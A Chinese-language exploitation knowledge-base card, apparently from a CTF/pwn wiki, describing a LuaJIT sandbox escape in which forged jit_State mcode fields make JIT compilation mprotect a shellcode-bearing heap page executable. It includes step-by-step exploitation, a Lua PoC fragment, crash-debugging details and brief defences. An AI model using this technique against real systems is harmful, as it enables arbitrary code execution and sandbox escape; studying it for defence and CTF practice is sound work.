---
id: binary-pwn-sandbox-escape-luajit-jit-state-mcode-mprotect-rx
title: LuaJIT 任意写伪造 jit_State 的 mcarea/mctop/mcbot/szmcarea 字段，触发 JIT 编译由 mcode 保护路径 mprotect 目标页为可执行后跳 shellcode
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: luajit-jit-state-mcarea-mctop-mcbot-mprotect-rx
tags:
- pwn
- sandbox-escape
- luajit
- jit
- mprotect
- mcode
- jit-state
- rwx-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1387
  verified_at: '2026-12-19T13:34:01+08:00'
  notes: 已通读原文核对：mctab 写 jit_State mcarea/mctop/mcbot/szmcarea、while 循环触发 JIT 编译、crash dump 佐证（asm_exitstub_gen rax=0x8000、lj_mcode_free rdi=0x9090…）、NOP 填充改 0x00、Linux 0x988 与目标构建 0x990 偏移差均与原文一致；dedup 与同 gadget 的源码级触发条件校准卡（另一篇）为 likely_duplicate，但分属不同构建/侧重点且互有引用，判定并列保留；原文未声明受影响版本，未设 affected_versions。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-luajit-jit-state-mcode-mprotect-rx/
draft: false
kb_aliases:
- LuaJIT mcode 区 mprotect
- jit_State mcarea 伪造
- 触发 JIT 编译改页权限属主为可执行
- luajit mcode_protect
- mctop mcbot szmcarea 伪造
- 堆页变可执行 mprotect
---

## 一句话结论

在已有任意写与任意调用的前提下，把 LuaJIT `jit_State` 的 `mcarea` 指向存放 shellcode 的 Lua 字符串页（0x1000 页对齐）、`szmcarea=0x1000`、`mctop=mcbot=该地址`（空子区间）、`mcprot=0`，再执行一段会被 JIT 编译的循环：LuaJIT 的 mcode 分配保护路径会对 `mcarea` 页调用 mprotect 置为可执行（PROT_READ|PROT_EXEC，页原为可读写堆页），随后用伪 GCfuncC 的 lua_CFunction 跳到 `asaddr` 执行 shellcode。

## 原理

- LuaJIT 的 JIT 代码区（mcode）从 mmap 得到的是 RW，写代码时 RW、提交执行时通过 mprotect 切成 RX。切权限只依赖 `jit_State` 里的 `mcarea`/`szmcarea`/`mcprot`（以及 `mctop`/`mcbot`）字段，而这些字段位于可被任意写的内存。
- 把字段改成“当前 mcode 区就是 asaddr 这一页”：`mcprot=0`（强制下次保护会真的调用 mprotect）、`mcarea=asaddr`、`mctop=mcbot=asaddr`、`szmcarea=0x1000`。触发 JIT 编译（执行 `while mctab[0] == 0 do end` 这类循环）时，分配器发现 mcbot 已顶到 mctop（空区间/空间不足）→ 走 mcode 保护路径对 mcarea 页 mprotect(PROT_EXEC) → `asaddr` 页变为可执行。
- `asaddr` 由攻击者构造的 Lua 字符串 `ashellcode = 填充 .. shellcode .. 填充`（至少一页）的地址向上页对齐得到：字符串数据本来就在堆上（RW），mprotect 后即可执行。
- **副作用坑**：被当作 mcarea 的页会挂进 jit_State 的 mcode area 链表（MCLink：`[0]=next`、`[1]=size`）。之后 `lj_mcode_free` 会按 `next = *(mc)` 遍历链表；如果页首是填充的 NOP（0x90…），next 就被解释成 0x9090909090909090 而崩溃（原文 crash dump 中 rdi=0x9090909090909090，崩在 lj_mcode_free 的 `mov rbx,[rdi]`）。把填充改成 0x00（让 next=NULL），并在 shellcode 里把该页从链表摘除（恢复原 mcarea），即可避免。
- **平台/构建差异坑**：`jit_State` 字段偏移随编译配置不同。原文 Linux 构建 `mcarea` 在 jit_State +0x988，目标 Zircon 构建在 +0x990（错了一个字段宽）；写错偏移会让 mcbot/szmcarea 串位（崩在 asm_exitstub_gen 往 0x8000 写）。需要按目标二进制的 lj_mcode_free / asm_exitstub_gen 反汇编（及崩溃 dump）校准 mctab 下标。

## 触发条件

- 目标进程嵌入 LuaJIT，JIT 开启（能触发一次编译），且已有任意写 + 任意调用原语（如 LuaJIT 字节码篡改沙箱逃逸）。
- 目标内核允许对可写页 mprotect 为可执行（含 R+X 的宽松 W^X；严格 W^X 内核会拒）。
- 能拿到 jit_State 的定位方式（原文经空字符串地址 + 固定偏移定位；或先任意读泄露）。
- 知道 jit_State 的字段布局（需按目标构建校准）。

## 利用步骤

1. 构造 Lua 字符串 `ashellcode = zeros4k .. shellcode .. zeros4k`（填充用 0x00，避免上面说的链表坑），`asaddr = (low32(ashellcode) + 16)` 再向上对齐到 0x1000。
2. 任意写 jit_State：`mctab[0]=0`(mcprot)、`[1]=asaddr`(mcarea)、`[2]=asaddr`(mctop)、`[3]=asaddr`(mcbot)、`[4]=0x1000`(szmcarea)。
3. 跑一个会触发 JIT 编译的循环（`while mctab[0] == 0 do end`），等 mcode 保护路径完成 mprotect。
4. 伪造 GCfuncC：`fshellcode = ... ub4(asaddr) ...`（KPRI(func)）后调用 → 进入 asaddr 的 shellcode。
5. shellcode 负责把伪造 mcarea 从链表摘除/恢复原值，然后 open/read/write 取 flag 或提权。

## PoC

原文 exp 关键片段（runtime 原语见关联卡）：

```lua
local nop4k = "\0"                       -- 原文先用 NOP(0x90) 崩溃，后改 0x00
for i = 1, 12 do nop4k = nop4k .. nop4k end
local ashellcode = nop4k .. shellcode .. nop4k
local asaddr = low32(ashellcode) + 16
asaddr = asaddr + 2^12 - (asaddr % 2^12)

local mcarea = mctab[1]
mctab[0] = 0
mctab[1] = asaddr / 2^52 / 2^1022
mctab[2] = mctab[1]
mctab[3] = mctab[1]
mctab[4] = 2^12 / 2^52 / 2^1022

while mctab[0] == 0 do end               -- 触发 JIT 编译 → mprotect RX

local fshellcode = ub4(low32("") + 132) .. "\0\0\0\0" .. ub4(asaddr) .. "\0\0\0\0"
fshellcode = -32760
fshellcode(mctab[1], mcarea)
```

原文调试佐证：崩溃 dump 的 bt 落在 asm_exitstub_gen（`mov byte ptr [rax], 6Ah` 处 rax=0x8000=误写的 szmcarea）、再往上是 lj_mcode_free（`mov rbx,[rdi]`，rdi=0x9090909090909090=NOP 填充）；把 NOP 改 0x00 后走通。

## 变体与关联

- 关联 [[binary-pwn-sandbox-escape-luajit-bytecode-kpri-tvalue-type-confusion-arb-rw-call]]（提供任意写/任意调用与 mctab 伪 table）。
- 同 gadget 的源码级触发条件与字段映射校准（另一篇，Linux 本地构建）：[[binary-pwn-sandbox-escape-luajit-mcode-mprotect-trigger-preconditions]]（`lj_mcode_abort` 需 `J->mcarea != 0`、`mcbot >= mctop` 逼出 `asm_mclimit`、`mcprot != prot`、`szallmcarea + sizemcode <= maxmcode` 四个前置；该构建 gdb 哨兵实测 `mctab[0..4]` → mcarea/mctop/mcbot/szmcarea/szallmcarea，公开片段 `mctab[0]=0` 恰好置 mcarea=0 不触发）。
- 关联 [[binary-pwn-sandbox-escape-libc-double-fnptr-call-pivot-forged-file-state]]：另一条思路不伪造 mcode 区，而是用 libc 双函数指针调用 + 伪造 lua_State/FILE 结构复用 luajit 内的 mprotect 相关函数（text_base+0x56ca0）再跳 shellcode。
- 无调试器环境（如 Zircon）可借崩溃时的 boot console dump（PC/RSP/寄存器、dso 基址与 mmap 映射、bt 列表）反推崩溃点。

## 检测与防御

- 运行时启用严格 W^X（mprotect 不允许 RW 页直接变 RX / 禁止同时可写可执行）；限制 mprotect/mmap；
- 沙箱不加载不可信字节码，从源头断开“先拿到任意写”的前提；
- 加固：jit_State 等关键结构可放只读页/做完整性校验。
